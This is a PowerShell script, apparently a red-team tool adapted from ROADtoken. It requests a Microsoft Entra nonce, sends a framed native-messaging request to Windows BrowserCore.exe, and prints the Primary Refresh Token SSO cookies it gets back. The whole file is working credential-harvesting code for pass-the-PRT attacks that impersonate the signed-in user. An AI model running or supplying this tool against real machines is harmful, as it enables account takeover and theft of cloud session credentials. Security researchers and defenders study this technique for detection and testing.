#Requires -Version 5.1
<#
Invoke-PRTCookie obtains authentication cookies through BrowserCore using the native messaging protocol and a freshly requested Microsoft Entra nonce.
Based on Dirk-jan Mollema's ROADtoken tool and technique.

.SYNOPSIS
    Obtain PRT cookies via BrowserCore.

.PARAMETER Raw
    Print the full JSON response instead of name/data pairs.
#>
[CmdletBinding()]
param(
    [switch]$Raw
)

$ErrorActionPreference = 'Stop'

$BrowserCoreLocations = @(
    (Join-Path $env:ProgramFiles 'Windows Security\BrowserCore\browsercore.exe'),
    (Join-Path $env:SystemRoot 'BrowserCore\browsercore.exe')
)

$NonceUrl = 'https://login.microsoftonline.com/common/oauth2/token'

function Get-Nonce {
    param([int]$TimeoutSec = 30)

    $body = 'grant_type=srv_challenge'

    $response = Invoke-WebRequest `
        -Uri $NonceUrl `
        -Method POST `
        -Body $body `
        -ContentType 'application/x-www-form-urlencoded' `
        -UseBasicParsing `
        -TimeoutSec $TimeoutSec

    $parsed = $response.Content | ConvertFrom-Json

    if (-not $parsed.Nonce) {
        throw "No 'Nonce' field in server response: $($response.Content)"
    }

    return [string]$parsed.Nonce
}

function Find-BrowserCore {
    foreach ($loc in $BrowserCoreLocations) {
        if (Test-Path -LiteralPath $loc -PathType Leaf) {
            return $loc
        }
    }

    return $null
}

function Build-Message {
    param(
        [Parameter(Mandatory)]
        [string]$NonceValue
    )

    $baseUri = 'https://login.microsoftonline.com/common/oauth2/authorize'
    $uri = "${baseUri}?sso_nonce=$NonceValue"

    return [ordered]@{
        method = 'GetCookies'
        uri    = $uri
        sender = 'https://login.microsoftonline.com'
    }
}

function Get-Cookies {
    param(
        [Parameter(Mandatory)]
        [string]$BrowserCorePath,

        [Parameter(Mandatory)]
        [hashtable]$Message
    )

    $payload = [System.Text.Encoding]::UTF8.GetBytes(
        ($Message | ConvertTo-Json -Compress)
    )

    $lenBytes = [BitConverter]::GetBytes([uint32]$payload.Length)

    if (-not [BitConverter]::IsLittleEndian) {
        [Array]::Reverse($lenBytes)
    }

    $framed = New-Object byte[] ($lenBytes.Length + $payload.Length)

    [Array]::Copy(
        $lenBytes,
        0,
        $framed,
        0,
        $lenBytes.Length
    )

    [Array]::Copy(
        $payload,
        0,
        $framed,
        $lenBytes.Length,
        $payload.Length
    )

    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $BrowserCorePath
    $psi.UseShellExecute = $false
    $psi.RedirectStandardInput = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    $psi.CreateNoWindow = $true

    $proc = New-Object System.Diagnostics.Process
    $proc.StartInfo = $psi

    [void]$proc.Start()

    $stdin = $proc.StandardInput.BaseStream
    $stdin.Write($framed, 0, $framed.Length)
    $stdin.Close()

    $ms = New-Object System.IO.MemoryStream

    $proc.StandardOutput.BaseStream.CopyTo($ms)
    $err = $proc.StandardError.ReadToEnd()

    $proc.WaitForExit()

    $out = $ms.ToArray()

    if ($out.Length -eq 0) {
        $detail = if ($err) {
            " (stderr: $($err.Trim()))"
        }
        else {
            ''
        }

        throw "BrowserCore returned no output$detail"
    }

    if ($out.Length -lt 4) {
        throw "Response too short to contain a length prefix: $([BitConverter]::ToString($out))"
    }

    $respLen = [BitConverter]::ToUInt32($out, 0)
    $bodyLen = [Math]::Min([int]$respLen, $out.Length - 4)

    $bodyBytes = New-Object byte[] $bodyLen
    [Array]::Copy($out, 4, $bodyBytes, 0, $bodyLen)

    try {
        $bodyText = [System.Text.Encoding]::UTF8.GetString($bodyBytes)
        return ($bodyText | ConvertFrom-Json)
    }
    catch {
        throw "Could not parse response body: $([BitConverter]::ToString($bodyBytes))"
    }
}

$browserCore = Find-BrowserCore

if (-not $browserCore) {
    [Console]::Error.WriteLine(
        'Could not find the file in one of the predefined locations'
    )
    exit 1
}

[Console]::Error.WriteLine('Requesting nonce')

try {
    $nonceValue = Get-Nonce
}
catch {
    [Console]::Error.WriteLine("Failed to fetch nonce: $_")
    exit 1
}

[Console]::Error.WriteLine("Using fetched nonce $nonceValue")

$message = Build-Message -NonceValue $nonceValue

try {
    $response = Get-Cookies `
        -BrowserCorePath $browserCore `
        -Message $message
}
catch {
    [Console]::Error.WriteLine("Error talking to BrowserCore: $_")
    exit 1
}

if ($Raw) {
    $response | ConvertTo-Json -Depth 20
    exit 0
}

$cookies = $null

if (
    $response -and
    $response.PSObject.Properties.Name -contains 'response'
) {
    $cookies = $response.response
}

if (-not $cookies) {
    $response | ConvertTo-Json -Depth 20
    exit 0
}

foreach ($cookie in $cookies) {
    $name = if ($null -ne $cookie.name) {
        $cookie.name
    }
    else {
        ''
    }

    $data = if ($null -ne $cookie.data) {
        $cookie.data
    }
    else {
        ''
    }

    Write-Output "${name}: ${data}"
}
